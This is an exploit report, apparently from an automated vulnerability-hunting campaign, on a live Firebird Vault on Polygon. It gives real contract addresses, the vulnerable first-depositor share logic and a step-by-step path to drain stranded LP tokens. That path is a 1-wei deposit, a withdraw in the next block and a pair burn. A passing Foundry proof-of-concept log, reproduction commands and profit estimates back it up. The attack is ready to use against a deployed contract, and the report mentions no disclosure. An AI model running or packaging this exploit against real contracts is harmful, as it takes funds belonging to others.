# Firebird — empty-supply Vault first-depositor captures stranded LP (Polygon)

- **Protocol:** Firebird (DEX Aggregator / Firebird Vault V1 system)
- **Queue rank:** 673 (`firebird`, wave 14 agent 12)
- **Chain:** Polygon (chain id 137)
- **Pinned block:** 99453000 (state also re-checked at head block ~99453697)
- **Verdict:** EXTRACTABLE — confidence **HIGH**
- **Net extraction:** **$1.90643** (0.953346826605652818 DAI + 0.953086 USDT, after 0.001001 USD mint cost) at pinned block; gross vault LP value $1.9068647; gas < $0.06 at conservative 100 gwei / POL $0.50 assumptions.
- **PoC:** `research/campaigns/remaining-defi-categories/waves/wave_14/work/firebird/fuzz/test/FirebirdVaultExploit.t.sol` (passed at block 99453000; gas 1,168,496 for the single-test sequence; log in `work/firebird/evidence/poc_run.log`)

## Addresses

| Role | Address |
|---|---|
| Vulnerable Firebird Vault | `0x1d96B742F93CB0038ECb7Aa9643807CF2657Ce7e` |
| Vault token (CAT-LP, Polycat DAI/USDT pair) | `0x8432E5C41C5c9Fd2A4c0c7deF017eFB4F89c1327` |
| CAT-LP token0 (DAI, 18 dec) | `0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063` |
| CAT-LP token1 (USDT, 6 dec) | `0xc2132D05D31c914a87C6611C10748AEb04B58e8F` |
| VaultController | `0x62c1b18902674aBEbb0b354dD4b3a511A73F97F0` |
| Strategy (StrategyPolycatLp) | `0xb6003fbaC426c331469FD61Fa1d8E9bb52D8dD19` |
| Polycat MasterChef (`farmPool`) | `0x0895196562C7868C5Be92459FaE7f877ED450452` |
| VaultMaster proxy / impl | `0x439392419b8bEEe085A3Fd913eF04e116cE99870` / `0x73e713F8e39F181D5fb5B60F178C82Ebb7d54649` |
| Firebird governance / strategist | `0xa20ca7c6705fB88847Cbf50549D7A38f4e99d32c` / `0xC5584892F5B81C58D0547891641a91c245C26209` (EOAs, privileged; not used) |

## State before the attack (Polygon block 99453000)

- `vault.token() == 0x8432E5C41C5c9Fd2A4c0c7deF017eFB4F89c1327` (CAT-LP).
- `vault.totalSupply() == 0` (no shares outstanding).
- `vault.balance() == 952,142,695,782` LP wei:
  - `vault.balance()` = `CAT-LP.balanceOf(vault) + VaultController.balanceOf() - pendingCompound()`.
  - `CAT-LP.balanceOf(vault) == 0`, `VaultController.balanceOf() == 952,142,695,782`, `pendingCompound() == 0` (the release window `endReleasingCompoundTime=1684405242` expired in 2023; `totalPendingCompound()` remains 952,142,695,782 but is fully released, so it is not subtracted).
  - Strategy `balanceOfPool() == 952,142,695,782` LP staked in Polycat MasterChef (`userInfo` amount).
- CAT-LP `totalSupply() == 1,517,449,090,285,365`; reserves `1,519.668389483416179729 DAI` and `1,520.844354 USDT`; the vault's 952,142,695,782 LP is **0.062746%** of the pair, worth `$1.9068647` (DefiLlama/price-recon value `vault_values.json`).
- `depositPaused() == 0`, `withdrawPaused() == 0`, `earnBefore() == 0`, `earnLowerlimit() == 1`, `withdrawalProtectionFee() == 0`, controller `withdrawalFee() == 0`, strategy `withdraw_fee == 0`, `investDisabled() == 0`.
- Controller has one approved strategy (`strategies(0).strategy == 0xb600...`, quota max, percent 100), and the strategy is authorized to withdraw from Polycat MasterChef.

## Source-level bug

Verified source (`Etherscan V2 chainid 137`): `VaultBase._deposit` in `Vault.sol` (Solidity 0.6.12, polygon scan verified 2021-07-24):

```solidity
if (totalSupply() == 0) {
    _shares = _amount;              // first depositor mints shares 1:1 with deposited amount
} else {
    _shares = (_amount.mul(totalSupply())).div(_pool);
}
```

When `totalSupply() == 0`, `_pool` (the vault's pre-existing `balance()`) is not used to set the share price. The first depositor mints `_amount` shares for `_amount` wei of LP, so depositing **1 wei** gives **1 wei share**. `VaultBase.withdrawFor` then computes:

```solidity
_output_amount = (balance().mul(_shares)).div(totalSupply());
```

At `totalSupply() == 1` and `balance() == 952,142,695,783` (after the 1 wei deposit), withdrawing the 1 wei share pays the entire `952,142,695,783` CAT-LP balance, capturing the pre-existing `952,142,695,782` LP.

The only protocol safety check is the anti-same-block mint/burn guard:

```solidity
_minterBlock = keccak256(abi.encodePacked(tx.origin, block.number)); // deposit
require(keccak256(abi.encodePacked(tx.origin, block.number)) != _minterBlock, "REENTR MINT-BURN"); // withdraw
```

An attacker using an EOA can simply submit the deposit and withdraw in two consecutive transactions/blocks (the PoC does `vm.roll(block.number + 1)`). `checkContract(msg.sender)` also accepts an EOA (`msg.sender == tx.origin`, no contract code).

On withdrawal, the vault has 0 CAT-LP on hand, so `withdrawFor` calls `controller.withdraw(952,142,695,783)`. The controller sees `strategy.balanceOf()` equal to the requested amount and calls `strategy.withdrawAll()`, which invokes `PolycatMasterChef.emergencyWithdraw(poolId)` and returns all staked LP to the vault. The vault transfers it to the attacker.

## Attack path (2 transactions + LP acquisition)

1. Acquire ≥1 wei of CAT-LP. The PoC mints LP permissionlessly via the pair by transferring a tiny amount of DAI/USDT and calling `pair.mint(attacker)` (minted 998,736 LP wei for 0.000001 DAI + 0.001 USDT). No purchase/allowance from other users is needed.
2. `CAT-LP.approve(vault, 1); vault.deposit(1, 0)`. Because `totalSupply()==0`, the vault mints 1 wei share to the attacker and stakes the 1 wei LP via `earn()`.
3. Next block/transaction (different `block.number`): `vault.withdraw(1, 0)`. The vault pays `952,142,695,783` CAT-LP to the attacker (the 1 wei deposited plus the stranded 952,142,695,782 LP), using the strategy's Polycat position.
4. Transfer all CAT-LP to the pair and call `pair.burn(attacker)`: receives `953,347,826,605,652,818` DAI wei and `954,086` USDT units.
5. Net after the PoC's tiny LP mint inputs (1e12 DAI wei + 1000 USDT units): **0.953346826605652818 DAI + 0.953086 USDT ≈ $1.90643**.

## PoC output

Command run on the Prized box (Foundry 1.10.1, fork at Polygon block 99453000):

```bash
cd $CAMP/waves/wave_14/work/firebird/fuzz
forge test -vvv --match-test test_emptySupplyVaultCapture
```

Result:

```
[PASS] test_emptySupplyVaultCapture() (gas: 1168496)
Logs:
  preBalance CAT-LP wei: 952142695782
  minted LP wei: 998736
  vault shares: 1
  withdraw out CAT-LP wei: 952142695783
  attacker gain CAT-LP wei: 952142695782
  DAI out wei: 953347826605652818
  USDT out units: 954086
  DAI profit wei: 953346826605652818
  USDT profit units: 953086
Suite result: ok. 1 passed; 0 failed
```

## Economics

- Gross stranded LP value at block 99453000: `$1.9068647` (recon `vault_values.json` value 1.9068647183785354; proportional pair reserves 1,519.668389483416179729 DAI + 1,520.844354 USDT).
- PoC net after tiny liquidity inputs: **$1.9064328266**.
- Gas: PoC sequence used 1,168,496 gas in one test transaction; real EOA flow is ~3-4 transactions (mint/approve/deposit + withdraw + burn) with similar order of magnitude. At a deliberately conservative 100 gwei POL and POL $0.500, 1.5M gas = 0.15 POL = **$0.075**; at typical Polygon gas costs it is <$0.01. Net after gas remains **≈$1.83–$1.90**.
- No capital lockup beyond one block; no flash loan, oracle, admin role, whitelist, or victim signature is needed.

## Non-extractable residual / other vaults

The same zero-supply condition exists in 5 vaults with non-zero `balance()` at the pin:

| Vault | Token | LP balance | Value (recon) | Note |
|---|---|---|---:|---|
| `0x1d96...` | CAT-LP DAI/USDT | 952,142,695,782 | $1.90686 | **Exploited in PoC** |
| `0x9b14...` | KyberDMM WPOL-DAI | 30,526,355,423,813 | $0.0000149 | KyberDMM LP; not a direct pair burn, negligible |
| `0x0ce1...` | KyberDMM WPOL-KNC | 336,816,266,820,088 | $0.0000771 | same |
| `0x9915...` | KyberDMM USDC-DAI | 19,652,833 | $0.0000405 | same |
| `0x81cc...` | KyberDMM USDC-WETH | 7,669,170 | $0.0008401 | same |

The four KyberDMM vaults require the KyberDMM router to remove liquidity; their combined value is <$0.001 and is not needed for the positive finding. The Firebird ReserveFund (`0x5d53...`, impl `0xd012...`) holds 16,374.63 USDC + 7.385M HOPE at the pin, but its public methods are restricted to fixed swap/fee/claim sinks and no unprivileged withdrawal was found; governance/strategist EOAs (`0xa20c...`, `0xc558...`) control admin paths and are not reachable.

## Risks / caveats

- **Thin liquidity / value:** extraction is real and permissionless but small (~$1.91 gross). The pair's DAI/USDT reserves are ~$3.04k; the 0.0627% LP claim is paid in the underlying tokens. Slippage is negligible for a direct proportional `burn` (no swap), but if liquidity is removed before the attack the value falls.
- **State drift:** the empty vault has remained empty since its release window expired (2023); at block 99453000 the state is live and the strategy is still staked in Polycat MasterChef. A governance rescue or strategy migration could remove the stranded LP before an attacker acts.
- **Same-block guard:** deposit and withdraw must be in different blocks; an EOA can do two consecutive transactions. A contract attacker is blocked by `checkContract` unless whitelisted.
- **Other chains:** KCC has 10 Firebird pairs and no active vault/treasury value; Ethereum/Arbitrum/Optimism/Base/BSC have routers/factories/formulas but zero factory pairs and only dust/stuck native (0.03 ETH on Base router); no comparable zero-supply vault with value was found there.

## Reproduction

```bash
cd [local-workspace]/research/campaigns/remaining-defi-categories/waves/wave_14/work/firebird/fuzz
forge build
forge test -vvv --match-test test_emptySupplyVaultCapture
```

The test forks Polygon at block 99453000 via `vm.createSelectFork("https://polygon.drpc.org", 99453000)`, reads deployed bytecode from the fork, and logs the before/after balances cited above. No private keys or broadcasts are used.
